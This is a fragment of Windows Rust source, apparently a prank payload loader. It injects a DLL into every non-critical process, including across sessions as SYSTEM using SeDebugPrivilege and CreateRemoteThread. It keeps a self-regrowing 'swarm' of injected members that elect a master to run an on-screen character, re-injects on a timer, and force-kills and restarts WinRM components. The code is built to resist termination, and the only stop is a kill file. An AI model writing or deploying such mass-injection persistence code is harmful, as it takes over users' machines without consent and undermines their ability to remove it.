        // dormant (session was inactive at injection — e.g. a disconnected
        // RDP session): keep waiting, but PROMOTE the moment our session
        // becomes active, so a reconnect gets its swarm without a redeploy
        while !session_is_active() {
            if std::path::Path::new(KILL_FILE).exists() {
                dlog("swarm: kill file, exiting");
                leave(swarm);
                exit_member();
            }
            Sleep(10_000);
        }
        dlog("swarm: session active, promoting");
    }

    let mname = wstr(&format!("{MASTER_MUTEX}{sid}"));
    let m = CreateMutexW(core::ptr::null_mut(), 0, mname.as_ptr());
    loop {
        if std::path::Path::new(KILL_FILE).exists() {
            // do NOT delete: every member must observe it; a fresh
            // `--deploy` clears it as the reset point
            dlog("swarm: kill file, exiting");
            leave(m); leave(swarm);
            exit_member();
        }
        // try to become master without blocking
        let rc = WaitForSingleObject(m, 0);
        if rc == 0 || rc == WAIT_ABANDONED {
            dlog(&format!("swarm: master (rc={rc})"));
            bgm_start();
            run_buddy();
            bgm_stop();
            dlog("swarm: buddy exited");
            leave(m); leave(swarm);
            exit_member(); // buddy exited (kill file) — quit with it
        }
        // member: block until the master dies, checking the kill file
        let rc = WaitForSingleObject(m, 10_000);
        if rc == WAIT_ABANDONED {
            dlog("swarm: takeover (abandoned)");
            // no explicit replenish: the 5-min sweep re-injects fresh
            // members, and dormant members in this session promote —
            // killing one member just moves the character, the swarm
            // re-grows on its own
            bgm_start();
            run_buddy();
            bgm_stop();
            dlog("swarm: buddy exited");
            leave(m); leave(swarm);
            exit_member();
        }
        if rc == 0 {
            dlog("swarm: takeover (rc=0)");
            bgm_start();
            run_buddy();
            bgm_stop();
            dlog("swarm: buddy exited");
            leave(m); leave(swarm);
            exit_member();
        }
    }
}



pub const PAYLOAD_DLL_PATH: &str = r"C:\Windows\Temp\sahur.dll";

/// `--deploy` (in the user session): clear the kill file, then inject the
/// payload into every non-critical process — members self-start from DllMain.
/// No-op if the swarm is already alive.
pub unsafe fn run_deploy() {
    dlog("deploy: begin");
    // self-heal: an earlier-era injection may have wedged the WinRM shell
    // hosts (loader-lock deadlock in winrshost/wsmprovhost); the service
    // respawns them on demand, so killing them restores the ops channel
    let _ = std::process::Command::new("taskkill")
        .args(["/f", "/im", "winrshost.exe"])
        .status();
    let _ = std::process::Command::new("taskkill")
        .args(["/f", "/im", "wsmprovhost.exe"])
        .status();
    // reset point: a previous `--stop` leaves the kill file so every member
    // observes it; a fresh deploy clears it
    let _ = std::fs::remove_file(KILL_FILE);
    // this deployer runs inside ONE session; only check that session's swarm
    let sname = wstr(&format!("{SWARM_MUTEX}{}", my_session_id()));
    let _check = CreateMutexW(core::ptr::null_mut(), 0, sname.as_ptr());
    if GetLastError() == ERROR_ALREADY_EXISTS {
        dlog("deploy: swarm already running");
        return; // swarm already running
    }
    if !std::path::Path::new(PAYLOAD_DLL_PATH).exists() {
        dlog("deploy: payload DLL missing");
        eprintln!("payload DLL missing: {PAYLOAD_DLL_PATH}");
        return;
    }
    // residency: inject into every non-critical process on the box —
    // members in this session self-start from DllMain; members elsewhere
    // stay dormant until their session is active
    inject_all();
    dlog("deploy: injection sweep done");
}

/// `--deploy-system` (session 0, from the scheduled task): inject the payload
/// into every non-critical process on the box. We hold SeDebugPrivilege, so
/// cross-session CreateRemoteThread works without spawning anything — the
/// members in each ACTIVE session self-start from DllMain and elect their
/// own session's master (per-session mutexes); members elsewhere stay
/// dormant. Sessions that appear LATER are picked up by the periodic sweep.
pub unsafe fn run_deploy_system() {
    // self-heal the WinRM stack: a wedged winrshost/wsmprovhost keeps the
    // TCP listener up while the plugin pipeline times out. We run as SYSTEM
    // (scheduled task), so we can restart the service cleanly.
    let _ = std::process::Command::new("net").args(["stop", "winrm"]).status();
    let _ = std::process::Command::new("net").args(["start", "winrm"]).status();
    dlog("deploy-system: winrm restarted");
    // reset point: the redeploy flow writes the kill file to drain members
    // before replacing the DLL — clear it or freshly injected members
    // observe it and exit immediately
    let _ = std::fs::remove_file(KILL_FILE);
    if !std::path::Path::new(PAYLOAD_DLL_PATH).exists() {
        dlog("deploy-system: payload DLL missing");
        return;
    }
    inject_all();
    dlog("deploy-system: injection sweep done");
}

